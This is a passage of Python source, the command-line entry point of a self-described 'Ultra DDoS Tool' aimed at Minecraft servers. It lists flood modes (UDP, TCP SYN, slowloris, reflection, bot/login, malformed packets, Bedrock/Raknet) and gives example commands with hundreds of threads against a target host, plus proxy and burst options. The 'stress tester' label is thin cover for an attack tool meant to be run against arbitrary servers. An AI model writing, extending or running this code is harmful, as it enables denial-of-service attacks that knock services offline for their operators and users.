    parser = argparse.ArgumentParser(
        description='VietHoang Ultra DDoS Tool - Minecraft Server Stress Tester',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=f"""
{Colors.CYAN}Available Attack Modes:{Colors.RESET}
  {Colors.GREEN}Basic:{Colors.RESET}
    udp         - UDP Flood (Standard)
    turbo       - UDP Flood (Maximum PPS)
    tcp-syn     - TCP SYN Flood (Raw Sockets, requires root)
    tcp         - TCP Connect Flood
    http        - Smart HTTP Flood
    slowloris   - Slowloris Attack
    reflection  - UDP Reflection Flood (Raw Sockets)
    mixed       - All methods combined

  {Colors.YELLOW}Minecraft Specific:{Colors.RESET}
    minecraft   - Bot/Login Flood
    mc-bot      - Same as minecraft
    mc-motd     - Status/Ping Spam
    mc-fake     - Fake Player Connections (Hold)
    mc-plugin   - Plugin Message Flood
    mc-amplify  - Handshake Amplification
    mc-malform  - Malformed Packet Attack
    mc-query    - Query Protocol Flood (UDP)
    mc-bedrock  - Bedrock/Raknet Flood (UDP)
    mc-mixed    - All MC methods combined

{Colors.MAGENTA}Examples:{Colors.RESET}
  python3 VietHoangDDoS.py 192.168.1.1 -p 25565 --mode mc-bot -t 200 -d 120
  python3 VietHoangDDoS.py server.com -p 25565 --mode mc-mixed --pulse -t 300
  sudo python3 VietHoangDDoS.py 10.0.0.1 -p 25565 --mode tcp-syn -t 500
        """
    )
    
    parser.add_argument('target', help='Target IP or hostname')
    parser.add_argument('-p', '--port', type=int, default=25565, help='Target port (default: 25565)')
    parser.add_argument('-t', '--threads', type=int, default=100, help='Number of threads (default: 100)')
    parser.add_argument('-d', '--duration', type=int, default=60, help='Attack duration in seconds (default: 60)')
    parser.add_argument('--mode', 
                        choices=['udp', 'turbo', 'tcp-syn', 'tcp', 'http', 'slowloris', 'reflection', 'mixed',
                                 'minecraft', 'mc-bot', 'mc-motd', 'mc-fake', 'mc-plugin', 
                                 'mc-amplify', 'mc-malform', 'mc-query', 'mc-bedrock', 'mc-mixed'],
                        default='minecraft',
                        help='Attack mode (default: minecraft)')
    parser.add_argument('--pulse', action='store_true', help='Enable Pulse/Burst mode (10s Active, 5s Pause)')
    parser.add_argument('--pps', type=int, default=0, help='Max PPS rate limit (0 = unlimited)')
    parser.add_argument('--proxies', type=str, help='Path to proxy list file (ip:port format)')
    parser.add_argument('--names', type=str, help='Path to custom bot names file')
    
    args = parser.parse_args()
    
    # Resolve hostname to IP
    try:
        target_ip = socket.gethostbyname(args.target)
    except socket.gaierror:
        print(f"{Colors.RED}[✗] Failed to resolve hostname: {args.target}{Colors.RESET}")
        sys.exit(1)
    
    tester = AdvancedDDoSTest(
        target_ip=target_ip,
        target_port=args.port,
        threads=args.threads,
        duration=args.duration,
        attack_mode=args.mode,
        pulse_mode=args.pulse,
        max_pps=args.pps,
        proxy_file=args.proxies,
        names_file=args.names
    )
    tester.run()

if __name__ == "__main__":
    main()